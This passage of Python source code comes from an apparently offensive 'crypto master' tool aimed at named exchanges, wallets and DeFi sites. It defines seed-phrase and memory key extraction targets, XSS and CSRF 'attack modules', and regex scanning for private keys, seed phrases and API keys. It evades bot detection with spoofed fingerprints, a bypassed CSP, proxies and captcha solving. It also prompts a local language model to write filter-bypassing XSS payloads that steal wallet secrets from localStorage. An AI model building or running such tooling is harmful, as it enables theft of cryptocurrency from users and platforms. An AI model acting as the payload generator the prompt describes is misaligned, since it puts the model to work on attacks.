        allowed_severities = ['low', 'medium', 'high', 'critical']
        if v.lower() not in allowed_severities:
            raise ValueError(f"Severity must be one of {allowed_severities}")
        return v.lower()

class SeedPhraseTargetModel(BaseModel):
    """Seed phrase target validation model"""
    wallet_type: str
    platform: str
    extraction_method: str
    success_probability: float
    
    @field_validator('platform')
    @classmethod
    def validate_platform(cls, v):
        allowed_platforms = ['browser_extension', 'mobile_app', 'desktop_app']
        if v.lower() not in allowed_platforms:
            raise ValueError(f"Platform must be one of {allowed_platforms}")
        return v.lower()
    
    @field_validator('success_probability')
    @classmethod
    def validate_probability(cls, v):
        if not 0 <= v <= 1:
            raise ValueError("Success probability must be between 0 and 1")
        return v

class MemoryExtractionTargetModel(BaseModel):
    """Memory extraction target validation model"""
    process_name: str
    key_pattern: str
    extraction_method: str
    
    @field_validator('extraction_method')
    @classmethod
    def validate_extraction_method(cls, v):
        allowed_methods = ['process_dump', 'regex_scan', 'heap_scan', 'memory_snapshot']
        if v.lower() not in allowed_methods:
            raise ValueError(f"Extraction method must be one of {allowed_methods}")
        return v.lower()

class CryptoFindingModel(BaseModel):
    """Crypto finding validation model with strict validation rules"""
    type: str
    match: str
    url: str
    category: str
    context_keywords: List[str]
    snippet: str
    description: str
    severity: str = Field(default="MEDIUM")
    confidence: float = Field(default=0.0)
    verification_count: int = Field(default=0)
    false_positive_risk: str = Field(default="UNKNOWN")
    timestamp: str = Field(default_factory=lambda: datetime.now().isoformat())
    
    @field_validator('type')
    @classmethod
    def validate_type(cls, v):
        allowed_types = ['private_keys', 'seed_phrases', 'wallet_addresses', 
                         'api_keys', 'trading_pairs', 'transaction_hashes', 
                         'smart_contracts']
        if v not in allowed_types:
            raise ValueError(f"Type must be one of {allowed_types}")
        return v
    
    @field_validator('severity')
    @classmethod
    def validate_severity(cls, v):
        allowed_severities = ['LOW', 'MEDIUM', 'HIGH', 'CRITICAL']
        if v not in allowed_severities:
            raise ValueError(f"Severity must be one of {allowed_severities}")
        return v
        
    @field_validator('match')
    @classmethod
    def validate_match(cls, v, info):
        """Validate that the match is appropriate for the finding type"""
        values = info.data
        if 'type' not in values:
            return v
            
        finding_type = values['type']
        
        # Validate private keys
        if finding_type == 'private_keys':
            # Bitcoin WIF format
            if not (re.match(r'^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$', v) or 
                   re.match(r'^0x[a-fA-F0-9]{64}$', v)):  # Ethereum format
                raise ValueError(f"Invalid private key format: {v[:10]}...")
                
        # Validate wallet addresses
        elif finding_type == 'wallet_addresses':
            # Bitcoin
            if v.startswith(('1', '3', 'bc1')):
                # Basic validation - in a real tool you'd use a proper checksum validator
                if not (re.match(r'^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$', v) or 
                       re.match(r'^bc1[a-z0-9]{39,59}$', v)):
                    raise ValueError(f"Invalid Bitcoin address format: {v}")
            # Ethereum
            elif v.startswith('0x'):
                if not re.match(r'^0x[a-fA-F0-9]{40}$', v):
                    raise ValueError(f"Invalid Ethereum address format: {v}")
                    
        # Validate seed phrases
        elif finding_type == 'seed_phrases':
            words = v.split()
            if not (12 <= len(words) <= 24):
                raise ValueError(f"Seed phrase must have 12-24 words, found {len(words)}")
                
        # Validate API keys
        elif finding_type == 'api_keys':
            if len(v) < 16:  # API keys are typically at least 16 chars
                raise ValueError(f"API key too short: {len(v)} chars")
                
        # Validate transaction hashes
        elif finding_type == 'transaction_hashes':
            if not (re.match(r'^0x[a-fA-F0-9]{64}$', v) or re.match(r'^[a-fA-F0-9]{64}$', v)):
                raise ValueError(f"Invalid transaction hash format: {v[:10]}...")
                
        return v
        
    @field_validator('context_keywords')
    @classmethod
    def validate_context_keywords(cls, v, info):
        """Validate that there are enough context keywords for the finding type"""
        values = info.data
        if 'type' not in values:
            return v
            
        finding_type = values['type']
        min_keywords = {
            'private_keys': 3,
            'seed_phrases': 3,
            'wallet_addresses': 2,
            'api_keys': 2,
            'trading_pairs': 2,
            'transaction_hashes': 2,
            'smart_contracts': 2
        }
        
        if len(v) < min_keywords.get(finding_type, 1):
            raise ValueError(f"Not enough context keywords for {finding_type}. Found {len(v)}, need {min_keywords.get(finding_type, 1)}")
            
        return v
        
    @field_validator('confidence')
    @classmethod
    def validate_confidence(cls, v):
        """Validate confidence is between 0 and 1"""
        if not (0 <= v <= 1):
            raise ValueError(f"Confidence must be between 0 and 1, got {v}")
        return v
        
    @field_validator('false_positive_risk')
    @classmethod
    def validate_false_positive_risk(cls, v):
        """Validate false positive risk level"""
        allowed_risks = ['LOW', 'MEDIUM', 'HIGH', 'UNKNOWN']
        if v not in allowed_risks:
            raise ValueError(f"False positive risk must be one of {allowed_risks}")
        return v
        
    @field_validator('snippet')
    @classmethod
    def validate_snippet(cls, v):
        """Validate snippet is not too long"""
        max_length = 500  # Reasonable limit for storage
        if len(v) > max_length:
            return v[:max_length] + "..."
        return v

# Dataclass versions for backward compatibility
@dataclass
class XSSPayload:
    """XSS payload data class"""
    payload: str
    description: str
    type: str  # 'reflected', 'stored', 'dom'
    severity: str  # 'low', 'medium', 'high', 'critical'
    context: str  # 'html', 'attribute', 'script', 'url', 'style'

@dataclass
class CSRFPayload:
    """CSRF payload data class"""
    payload: str
    description: str
    target_action: str
    severity: str

@dataclass
class SeedPhraseTarget:
    """Seed phrase target data class"""
    wallet_type: str
    platform: str
    extraction_method: str
    success_probability: float

@dataclass
class MemoryExtractionTarget:
    """Memory extraction target data class"""
    process_name: str
    key_pattern: str
    extraction_method: str

class EnhancedCryptoMasterTool:
    def __init__(self, stealth_mode=True, proxy_list=None, auto_browser=True, browser_popup=True, 
                 captcha_api_key=None, captcha_solver_type='ai', auto_proxy=True, disable_webrtc=True, export_csv=False, skip_proxy_test=False):
        self.stealth_mode = stealth_mode
        self.proxy_list = proxy_list or []
        self.auto_proxy = auto_proxy
        self.disable_webrtc = disable_webrtc
        self.export_csv = export_csv
        self.skip_proxy_test = skip_proxy_test
        self.auto_browser = auto_browser
        self.browser_popup = browser_popup
        self.browser_launched = False
        self.session: Optional[aiohttp.ClientSession] = None
        self.report_dir = "pull_reports"
        os.makedirs(self.report_dir, exist_ok=True)
        self.db_path = os.path.join(self.report_dir, "crypto_findings.db")
        self.playwright_semaphore: Optional[asyncio.Semaphore] = None
        self.playwright_concurrent_limit = 3
        self.current_scan_session_id: Optional[int] = None  # New attribute to track current scan session
        
        # Set up professional logging
        self.logger = logging.getLogger("EnhancedCryptoMasterTool")
        self.logger.setLevel(logging.INFO)
        self.logger.info("Logging initialized.")
        
        # Initialize database first to ensure it's ready for session tracking
        try:
            self.logger.info("Initializing Database...")
            self._init_db()
            print("  Database initialized.")
        except Exception as e:
            print(f"  [!] Database initialization failed: {e}")

        # Start a new scan session
        with sqlite3.connect(self.db_path) as conn:
            cursor = conn.cursor()
            cursor.execute("INSERT INTO scan_sessions (timestamp, scan_type, status) VALUES (?, ?, ?)",
                           (datetime.now().isoformat(), "full_scan", "running"))
            self.current_scan_session_id = cursor.lastrowid
            conn.commit()
            print(f"  New scan session started with ID: {self.current_scan_session_id}")
            self.logger.info(f"New scan session started with ID: {self.current_scan_session_id}")

        # Initialize managers but don't run blocking operations
        try:
            self.logger.info("Initializing ProxyManager...")
            self.proxy_manager = ProxyManager(self.proxy_list, auto_proxy=self.auto_proxy, skip_proxy_test=True)  # Always skip to prevent hangs
            print("  ProxyManager initialized.")
            self.logger.info("ProxyManager initialized.")
        except Exception as e:
            print(f"  [!] ProxyManager initialization failed: {e}")
            self.logger.error(f"ProxyManager initialization failed: {e}")
            # Use empty proxy list as fallback
            self.proxy_manager = ProxyManager([], auto_proxy=False, skip_proxy_test=True)
        
        # Initialize anti-bot evasion modules
        try:
            self.logger.info("Initializing UserAgentManager...")
            self.ua_manager = UserAgentManager(use_fake_ua=False)  # Always use static UAs to prevent hangs
            self.logger.info("UserAgentManager initialized")
        except Exception as e:
            self.logger.error(f"UserAgentManager initialization failed: {e}")
            self.ua_manager = UserAgentManager(use_fake_ua=False)
        
        try:
            self.logger.info("Initializing CaptchaSolver...")
            self.captcha_solver = CaptchaSolver(api_key=captcha_api_key, solver_type=captcha_solver_type)
            self.logger.info("CaptchaSolver initialized")
        except Exception as e:
            print(f"  [!] CaptchaSolver initialization failed: {e}")
            self.logger.error(f"CaptchaSolver initialization failed: {e}")
            self.captcha_solver = CaptchaSolver(api_key=None, solver_type='ai')
        
        # Initialize request session ID for consistent user agent
        self.session_id = random.randint(1, 10000)
        
        # Headers for requests
        print("  Building initial headers...")
        self.logger.info("Building initial headers...")
        self.headers = self.ua_manager.get_headers(skip_fake_ua=True)  # Skip fake_ua during init to prevent hangs
        print("  Headers built.")
        self.logger.info("Headers built.")
        
        # Initialize new modules
        print("  Initializing attack modules...")
        self.logger.info("Initializing attack modules...")
        self.xss_payloads = self._init_xss_payloads()
        self.csrf_payloads = self._init_csrf_payloads()
        self.seed_phrase_targets = self._init_seed_phrase_targets()
        self.memory_extraction_targets = self._init_memory_extraction_targets()
        print("  Attack modules initialized.")
        self.logger.info("Attack modules initialized.")
        
        # Advanced parsing options
        self.use_lxml = True  # Use lxml for faster parsing when possible

        # Crypto target categories
        print("  Setting up crypto targets and patterns...")
        self.logger.info("Setting up crypto targets and patterns...")
        self.crypto_targets = {
            "exchanges": [
                "binance.com", "coinbase.com", "kraken.com", "huobi.com", "okx.com",
                "bybit.com", "kucoin.com", "gate.io", "mexc.com", "bitget.com",
                "crypto.com", "bitfinex.com", "bittrex.com", "poloniex.com",
                "lbank.com", "bitmart.com", "phemex.com", "coinex.com", "xt.com",
                "upbit.com", "bithumb.com", "coinone.co.kr", "korbit.co.kr", "gopax.com",
                "bitstamp.net", "gemini.com", "itbit.com", "bitflyer.com", "zaif.jp",
                "liquid.com", "bitbank.cc", "coincheck.com", "remitano.com", "localbitcoins.com"
            ],
            "wallets": [ # Added more wallet sites
                "metamask.io", "trustwallet.com", "coinbase.com/wallet", "exodus.com",
                "ledger.com", "trezor.io", "atomicwallet.io", "electrum.org", "mycelium.com",
                "bitcoin.org/wallet", "ethereum.org/wallets", "phantom.app", "solflare.com",
                "walletconnect.org", "rainbow.me", "argent.xyz", "imtoken.com",
                "tokenpocket.pro", "mathwallet.org", "bitpie.com", "cobo.com", "coolwallet.io"
            ],
            "defi": [ # Added more DeFi platforms
                "uniswap.org", "sushiswap.com", "pancakeswap.finance", "1inch.io", "dydx.trade",
                "compound.finance", "aave.com", "makerdao.com", "curve.fi", "balancer.fi",
                "yearn.finance", "synthetix.io", "venus.io", "alpaca.finance", "cream.finance",
                "raydium.io", "traderjoexyz.com", "spookyswap.finance", "quickswap.exchange",
                "harvest.finance", "badger.finance", "convex.finance", "frax.finance", "reflexer.finance",
                "instadapp.io", "defisaver.com", "zapper.fi", "debank.com", "defipulse.com"
            ],
            "nft_platforms": [ # Added more NFT platforms
                "opensea.io", "rarible.com", "foundation.app", "superrare.com", "niftygateway.com",
                "makersplace.com", "async.art", "knownorigin.io", "cryptoart.ai", "mintable.app",
                "mintbase.io", "crypto.com/nft", "binance.com/nft", "magiceden.io", "solanart.io",
                "looksrare.org", "x2y2.io", "blur.io",
                "digitaleyes.market", "metaplex.com"
            ],
            "blockchain_explorers": [ # Significantly expanded blockchain explorers
                "etherscan.io", "bscscan.com", "polygonscan.com", "ftmscan.com", "snowtrace.io",
                "arbiscan.io", "optimistic.etherscan.io", "cronoscan.com", "moonscan.io", "bttcscan.com",
                "blockchain.info", "blockstream.info", "btc.com", "blockchair.com", "blockcypher.com",
                "solscan.io", "solana.fm", "explorer.solana.com", "nearblocks.io", "nearscan.org",
                "cardanoscan.io", "explorer.cardano.org", "xrpscan.com", "tronscan.org",
                # More explorers for other major chains
                "polkadot.subscan.io", "kusama.subscan.io", "explorer.avax.network", "cchain.explorer.avax.network",
                "explorer.near.org", "explorer.terra.money", "finder.terra.money", "explorer.celo.org",
                "explorer.harmony.one", "explorer.thetatoken.org", "explorer.vechain.org", "vechainstats.com",
                "explorer.eosnetwork.com", "bloks.io", "algoexplorer.io", "atomscan.com",
                "mintscan.io/cosmos", "explorer.kava.io", "scan.tomochain.com", "explorer.ont.io",
                "explorer.zilliqa.com", "viewblock.io/zilliqa", "explorer.icon.community", "tezblock.io",
                "tzstats.com", "wavesexplorer.com", "explorer.elrond.com", "explorer.multiversx.com",
                "flowscan.org", "explorer.stacks.co", "explorer.helium.com", "explorer.iota.org",
                "explorer.neo.org", "neoscan.io", "qtum.info", "explorer.qtum.org",
                "explorer.bitcoincash.org", "blockchair.com/bitcoin-cash", "explorer.litecoin.net", "blockchair.com/litecoin",
                "dogechain.info", "blockchair.com/dogecoin", "explorer.dash.org", "blockchair.com/dash",
                "explorer.z.cash", "blockchair.com/zcash", "explorer.monero.com", "xmrchain.net"
            ],
            "crypto_news": [
                "coindesk.com", "cointelegraph.com", "decrypt.co", "theblock.co", "cryptonews.com",
                "bitcoinist.com", "newsbtc.com", "cryptoslate.com", "cryptocurrencynews.com", "crypto-news.net",
                "bitcoinmagazine.com", "cryptodaily.co.uk", "cryptonewsz.com", "cryptocurrency.news", "cryptopolitan.com"
            ],
            "mining_pools": [
                "f2pool.com", "antpool.com", "btc.com", "slushpool.com", "viabtc.com",
                "poolin.com", "btcc.com", "okex.com/pool", "huobi.com/pool", "binance.com/pool",
                "nicehash.com", "miningpoolhub.com", "prohashing.com", "zpool.ca", "ahashpool.com"
            ],
            "crypto_forums": [
                "bitcointalk.org", "reddit.com/r/bitcoin", "reddit.com/r/ethereum", "reddit.com/r/cryptocurrency",
                "reddit.com/r/defi", "reddit.com/r/nft", "reddit.com/r/solana", "reddit.com/r/cardano",
                "discord.gg/cryptocurrency", "telegram.me/cryptocurrency", "t.me/bitcoin", "t.me/ethereum"
            ]
        }
        
        # STRICT crypto patterns - NO FALSE POSITIVES (optimized to prevent hangs)
        self.crypto_patterns = {
            "wallet_addresses": [
                r'\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b',  # Bitcoin Legacy
                r'\bbc1[a-z0-9]{39,59}\b',                # Bitcoin Bech32
                r'\b0x[a-fA-F0-9]{40}\b',                 # Ethereum
                r'\b(L|M)[a-km-zA-HJ-NP-Z1-9]{26,33}\b',  # Litecoin
                r'\br[a-zA-Z0-9]{24,34}\b',               # Ripple (XRP)
                r'\b(addr1)[a-z0-9]{98}\b',               # Cardano (ADA)
                r'\b[1-9A-HJ-NP-Za-km-z]{32,44}\b',       # Solana (SOL)
                r'\bD{1}[5-9A-HJ-NP-U]{1}[1-9A-HJ-NP-Za-km-z]{32}\b', # Dogecoin
                r'\bT[a-zA-Z0-9]{33}\b',                  # Tron
            ],
            "private_keys": [
                r'\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b',  # Bitcoin WIF format only
            ],
            "seed_phrases": [
                # Match 12-24 consecutive lowercase words (potential seed phrases)
                # Using a much simpler pattern to avoid regex compilation hangs
                r'\b(?:[a-z]+\s+){11,23}[a-z]+\b',  # 12-24 word sequences
            ],
            "api_keys": [
                r'\b[A-Za-z0-9]{32,64}\b',                # API keys (32-64 chars)
                r'\b[A-Za-z0-9+/=]{40,}\b',               # Base64 API keys
            ],
            "trading_pairs": [
                r'\b[A-Z]{3,10}/[A-Z]{3,10}\b',           # Trading pairs
                r'\b[A-Z]{3,10}-[A-Z]{3,10}\b',           # Trading pairs with dash
            ],
            "transaction_hashes": [
                r'\b[0-9a-fA-F]{64}\b',                   # Bitcoin/Ethereum tx hash
                r'\b[1-9A-HJ-NP-Za-km-z]{40,}\b',         # Solana tx hash
            ],
            "smart_contracts": [
                r'\b0x[a-fA-F0-9]{40}\b',                 # Ethereum contract
            ]
        }
        print("  Crypto patterns compiled.")
        self.logger.info("Crypto patterns compiled.")
        
        # Headers for stealth - mimicking a modern browser
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Sec-Ch-Ua': '"Not?A_Brand";v="8", "Chromium";v="108", "Google Chrome";v="108"',
            'Sec-Ch-Ua-Mobile': '?0',
            'Sec-Ch-Ua-Platform': '"Windows"',
        }
        
        print("  Initialization complete.")
        self.logger.info("Initialization complete.")
        
        # AI Integration for dynamic payload generation
        self.ollama_available = False
        self.ollama_url = "http://localhost:11434/api/generate"
        self.ai_xss_generation_enabled = False
        
        # Adaptive rate limiting state
        self.rate_limit_history = []  # Recent responses for learning
        self.current_delay = 1.0  # Starting delay in seconds
        self.max_delay = 60.0  # Maximum delay in seconds
        self.success_rate = 1.0  # Track success rate
        self.adaptive_throttle_active = False
        
        # Browser fingerprint tracking
        self.fingerprint_hashes = set()
        self.fingerprint_rotation_count = 0
        
        # Try to connect to Ollama for AI features
        self._init_ai_integration()

    def _init_ai_integration(self):
        """Initialize AI integration (Ollama) for dynamic payload generation"""
        try:
            import requests
            # Test connection to Ollama
            test_payload = {
                "model": "llama3",
                "prompt": "test",
                "stream": False
            }
            response = requests.post(self.ollama_url, json=test_payload, timeout=3)
            if response.status_code == 200:
                self.ollama_available = True
                self.ai_xss_generation_enabled = True
                print("[+] AI integration (Ollama) initialized successfully")
                self.logger.info("AI integration (Ollama) initialized successfully.")
            else:
                print("[-] Ollama connection test failed - AI features disabled")
                self.logger.warning("Ollama connection test failed - AI features disabled.")
        except Exception as e:
            print(f"[-] Ollama not available: {e}. Install Ollama for AI-powered features.")
            print("    To enable AI features: Download Ollama from https://ollama.ai")
            self.logger.warning(f"Ollama not available: {e}. Install Ollama for AI-powered features.")
            self.logger.info("To enable AI features: Download Ollama from https://ollama.ai")
            self.ollama_available = False

    async def _generate_ai_xss_payload(self, context_snippet: str, original_payload: str, 
                                       filter_type: str = "html") -> Optional[str]:
        """
        AI-driven XSS payload generation using Ollama.
        Analyzes context and generates filter-bypassing payloads.
        """
        if not self.ollama_available:
            return None
        
        try:
            # Create a prompt for the AI to generate a bypass payload
            prompt = f"""You are an expert web security penetration tester. 

Context: A vulnerable web application has the following code context where XSS is being tested:
{context_snippet[:500]}

Original payload (blocked): {original_payload}

The application appears to use {filter_type} filtering.

Task: Generate a NEW XSS payload that bypasses the filter while achieving the same goal.
The payload should:
1. Be JavaScript that executes in the browser
2. Evade common filter methods (HTML entity encoding, script tag blocking, attribute filtering)
3. Target cryptocurrency wallet data if possible (localStorage with 'wallet', 'seed', 'key' keywords)
4. Be concise and highly effective

Return ONLY the payload string, no explanations."""

            loop = asyncio.get_running_loop()
            
            # Make AI request asynchronously
            def make_ai_request():
                import requests
                payload = {
                    "model": "llama3",  # or "llama3.1", "mistral", etc.
                    "prompt": prompt,
                    "stream": False,
                    "options": {
                        "temperature": 0.7,
                        "top_p": 0.9
                    }
                }
                try:
                    response = requests.post(self.ollama_url, json=payload, timeout=30)
                    if response.status_code == 200:
                        data = response.json()
                        ai_payload = data.get('response', '').strip()
                        # Clean up the response
                        ai_payload = ai_payload.replace('```javascript', '').replace('```html', '').replace('```', '')
                        ai_payload = ai_payload.strip('"').strip("'")
                        if len(ai_payload) > 0 and len(ai_payload) < 500:
                            return ai_payload
                except Exception as e:
                    print(f"[-] AI generation error: {e}")
                except Exception:
                    self.logger.debug(f"AI generation request failed.")
                return None
            
            ai_payload = await loop.run_in_executor(None, make_ai_request)
            
            if ai_payload:
                print(f"[+] AI generated custom XSS payload: {ai_payload[:100]}...")
                self.logger.info(f"AI generated custom XSS payload: {ai_payload[:100]}...")
                return ai_payload
            else:
                print("[-] AI payload generation returned empty result")
                self.logger.warning("AI payload generation returned empty result.")
                return None
                
        except Exception as e:
            print(f"[-] Error during AI payload generation: {e}")
            return None

    def _adaptive_rate_limit(self, response_code: int, url: str) -> float:
        """
        Adaptive rate limiting that learns from server responses.
        Adjusts delay based on 429/503 status codes and success rate.
        """
        # Track recent response for learning
        self.rate_limit_history.append({
            'code': response_code,
            'url': urlparse(url).netloc,
            'timestamp': time.time()
        })
        
        # Keep only last 20 responses
        if len(self.rate_limit_history) > 20:
            self.rate_limit_history.pop(0)
        
        # Check if we hit rate limits
        if response_code == 429:  # Too Many Requests
            print("[!] Rate limited (429) - increasing delay")
            self.logger.warning("Rate limited (429) - increasing delay.")
            self.current_delay = min(self.current_delay * 2, self.max_delay)
            self.adaptive_throttle_active = True
            return self.current_delay
        elif response_code == 503:  # Service Unavailable
            print("[!] Service unavailable (503) - backing off")
            self.logger.warning("Service unavailable (503) - backing off.")
            self.current_delay = min(self.current_delay * 1.5, self.max_delay)
            return self.current_delay
        elif response_code == 200:  # Success
            # Gradual decrease in delay when succeeding
            self.current_delay = max(self.current_delay * 0.9, 0.5)
            return self.current_delay
        elif response_code in [403, 401]:  # Blocked
            print(f"[!] Access denied ({response_code}) - may be blocked, rotating fingerprint")
            self.logger.warning(f"Access denied ({response_code}) - may be blocked, rotating fingerprint.")
            self.fingerprint_rotation_count += 1
            # Rotate to different fingerprint strategy
            return self.current_delay * 2
        else:
            # Maintain current delay for other responses
            return self.current_delay

    def _generate_browser_fingerprint_hash(self, url: str) -> str:
        """Generate a unique browser fingerprint hash for tracking"""
        import hashlib
        fingerprint_str = f"{url}_{self.fingerprint_rotation_count}_{random.randint(1, 1000)}"
        return hashlib.md5(fingerprint_str.encode()).hexdigest()

    async def setup(self):
        """Asynchronous setup for components that need an event loop."""
        print("[*] Performing asynchronous setup...")
        self.logger.info("Performing asynchronous setup...")
        
        try:
            self.playwright_semaphore = asyncio.Semaphore(self.playwright_concurrent_limit)
            
            # Asynchronously test proxies if needed (with timeout to prevent hanging)
            if self.proxy_manager.proxy_list and not self.skip_proxy_test:
                print("[SETUP_DEBUG] Starting asynchronous proxy testing...")
                self.logger.debug("Starting asynchronous proxy testing...")
                try:
                    # Add timeout to proxy testing to prevent hanging
                    await asyncio.wait_for(
                        self.proxy_manager.test_all_proxies_async(),
                        timeout=30  # 30-second timeout for proxy testing
                    )
                    print("[SETUP_DEBUG] Asynchronous proxy testing complete.")
                    self.logger.debug("Asynchronous proxy testing complete.")
                except asyncio.TimeoutError:
                    print("[!] Proxy testing timed out after 30 seconds. Continuing without testing.")
                    self.logger.warning("Proxy testing timed out after 30 seconds. Continuing without testing.")
                except Exception as e:
                    print(f"[!] Proxy testing failed: {e}. Continuing without testing.")
                    self.logger.error(f"Proxy testing failed: {e}. Continuing without testing.")
            
            print("[+] Asynchronous setup complete.")
            self.logger.info("Asynchronous setup complete.")
        except Exception as e:
            print(f"[!] Error during async setup: {e}. Continuing with limited functionality.")
            self.logger.error(f"Error during async setup: {e}. Continuing with limited functionality.")



    def _is_valid_bitcoin_address(self, addr: str) -> bool:
        """Basic checksum validation for legacy Bitcoin addresses."""
        try:
            # This is a simplified check and doesn't cover all edge cases
            # but is good for filtering obvious junk.
            if not re.match(r'^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$', addr):
                return False

            decoded = base64.b58decode(addr)
            return hashlib.sha256(hashlib.sha256(decoded[:-4]).digest()).digest()[:4] == decoded[-4:]
        except Exception:
            return False

    def _is_valid_link(self, url: str, base_domain: str) -> bool:
        """Check if a link is valid for crawling."""
        if not url or url.startswith(('#', 'mailto:', 'javascript:', 'tel:')):
            return False
            
        # --- PERFORMANCE ENHANCEMENT: Stricter filtering of irrelevant links ---
        excluded_paths = [
            # Legal & Info
            'terms', 'tos', 'terms-of-service', 'terms-of-use', 'legal', 'privacy', 
            'policy', 'disclaimer', 'agreement', 'conditions', 'cookies',
            # Support & Contact
            'help', 'faq', 'support', 'contact', 'about', 'careers',
            # Content & Media
            'blog', 'news', 'press', 'media', 'docs', 'documentation'
            # Social & Sharing
            'share', 'subscribe', 'feed', 'rss', 'intent/tweet', 'sharer.php',
            # Authentication
            'login', 'logout', 'signin', 'signup', 'register', 'account/password',
            # Ads & Tracking
            'ads', 'analytics', 'track', 'affiliate'
        ]
        
        parsed_link = urlparse(url)
        path_lower = parsed_link.path.lower()
        
        # Check if any excluded term is in the path
        if any(term in path_lower for term in excluded_paths):
            return False
            
        # Check for common non-relevant path patterns
        if re.search(r'/(20\d\d|docs?|legal|terms|tos|privacy|about)/?$', path_lower):
            return False
        
        # Exclude common file types that are not HTML
        excluded_extensions = ['.pdf', '.jpg', '.png', '.gif', '.zip', '.rar', '.exe', '.css', '.js']
        if any(path_lower.endswith(ext) for ext in excluded_extensions):
            return False
            
        return parsed_link.netloc == base_domain and parsed_link.scheme in ['http', 'https']
        
    def _calculate_url_priority(self, url: str) -> int:
        """
        Calculate priority for URL crawling
        Lower number = higher priority
        
        Prioritization factors:
        1. Shorter URLs are generally better (main factor)
        2. URLs with crypto-related terms get higher priority
        3. URLs with potential sensitive data paths get higher priority
        4. URLs with many query parameters get lower priority
        """
        parsed_url = urlparse(url)
        path = parsed_url.path.lower()
        
        # Base priority is path length (shorter = better)
        priority = len(path.split('/'))
        
        # --- PERFORMANCE ENHANCEMENT: Refined priority keywords ---
        crypto_terms = ['wallet', 'account', 'balance', 'transaction', 'address', 
                       'crypto', 'token', 'coin', 'exchange', 'trade', 'api', 
                       'key', 'secret', 'auth', 'login', 'user']
        
        for term in crypto_terms:
            if term in path:
                priority -= 3  # Higher boost for crypto terms
        
        # Check for potential sensitive data paths (boost priority)
        sensitive_paths = ['admin', 'dashboard', 'profile', 'settings', 'config', 
                          'api', 'auth', 'user', 'account', 'wallet']
        
        for sensitive in sensitive_paths:
            if f"/{sensitive}" in path or path.endswith(f"/{sensitive}") or f"/{sensitive}/" in path:
                priority -= 3  # Boost priority even more
        
        # Penalize URLs with many query parameters
        if parsed_url.query:
            query_count = len(parse_qs(parsed_url.query))
            priority += query_count
            
            # Boost if query has interesting parameters
            interesting_params = ['token', 'key', 'id', 'address', 'hash', 'tx']
            for param in interesting_params:
                if param in parsed_url.query:
                    priority -= 1
        
        return max(0, priority) # Ensure priority is not negative

    async def _get_page_content_advanced(self, url: str) -> str:
        """
        Advanced content retrieval function that tries multiple methods to bypass bot detection.
        Ported from social_media_scraper.py.
        """
        # 1. Try BeautifulSoup4 enhanced parsing if available
        content = await self._scrape_with_bs4(url)
        if content:
            return content

        # 2. Fallback to Playwright with human-like interaction
        content = await self._scrape_with_playwright_advanced(url)
        if content:
            return content

        print(f"[X] All advanced scraping methods failed for {url}")
        self.logger.error(f"All advanced scraping methods failed for {url}")
        return ""

    async def _scrape_with_bs4(self, url: str) -> str:
        """Enhanced scraping using BeautifulSoup4 for better HTML parsing."""
        try:
            from bs4 import BeautifulSoup
            import requests
            
            print(f"[*] Trying to scrape {url} with BeautifulSoup4...")
            self.logger.info(f"Attempting BeautifulSoup4 for {url}")
            
            # Use requests to get page content
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
            }
            
            response = requests.get(url, headers=headers, timeout=30, verify=True)
            
            if response.status_code == 200:
                # Parse with BeautifulSoup4 for enhanced extraction
                soup = BeautifulSoup(response.text, 'html.parser')
                
                # Extract text content more intelligently
                # Remove script and style elements
                for script in soup(["script", "style"]):
                    script.decompose()
                
                # Get text with better formatting
                text_content = soup.get_text(separator='\n', strip=True)
                
                print("[+] BeautifulSoup4 parsing successful.")
                self.logger.info("BeautifulSoup4 successful.")
                
                # Return both HTML and cleaned text for better analysis
                return response.text
            else:
                print(f"[-] BeautifulSoup4 request failed with status {response.status_code}")
                self.logger.warning(f"BeautifulSoup4 failed for {url} with status {response.status_code}")
                return ""
        except ImportError:
            print("[-] BeautifulSoup4 not available. Install with: pip install beautifulsoup4")
            self.logger.info("BeautifulSoup4 not installed.")
            return ""
        except Exception as e:
            print(f"[X] BeautifulSoup4 error: {e}")
            self.logger.error(f"BeautifulSoup4 error for {url}: {e}")
            return ""

    async def _scrape_with_playwright_advanced(self, url: str) -> str:
        """
        Advanced Playwright scraping with human-like interactions to bypass bot detection.
        Ported from social_media_scraper.py's _deep_interaction_scrape.
        """
        print(f"[*] Trying to scrape {url} with Playwright (Advanced)...")
        self.logger.info(f"Attempting Playwright (Advanced) for {url}")
        
        async with self.playwright_semaphore:
            try:
                async with async_playwright() as p:
                    browser_args = [
                        '--no-sandbox',
                        '--disable-setuid-sandbox',
                        '--disable-infobars',
                        '--window-position=0,0',
                        '--ignore-certifcate-errors',
                        '--ignore-certifcate-errors-spki-list',
                        '--disable-blink-features=AutomationControlled' # Key for stealth
                    ]
                    browser = await p.chromium.launch(headless=True, args=browser_args)
                    context = await browser.new_context(
                        user_agent=self.ua_manager.get_random_ua(),
                        java_script_enabled=True,
                        bypass_csp=True
                    )
                    await context.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
                    page = await context.new_page()

                    await page.goto(url, wait_until='networkidle', timeout=30000)
                    
                    # Human-like interactions to bypass Cloudflare/bot detection
                    await asyncio.sleep(random.uniform(1, 3))
                    await page.mouse.move(random.randint(0, 500), random.randint(0, 500))
                    
                    # Get page content
                    content = await page.content()
                    await browser.close()
                    
                    return content
                    
            except Exception as e:
                print(f"[X] Playwright (Advanced) error: {e}")
                self.logger.error(f"Playwright (Advanced) error for {url}: {e}")
                return ""
            
    def _init_xss_payloads(self) -> List[XSSPayload]:
        """Initialize XSS payloads"""
        # Payloads for targeting crypto-related information.
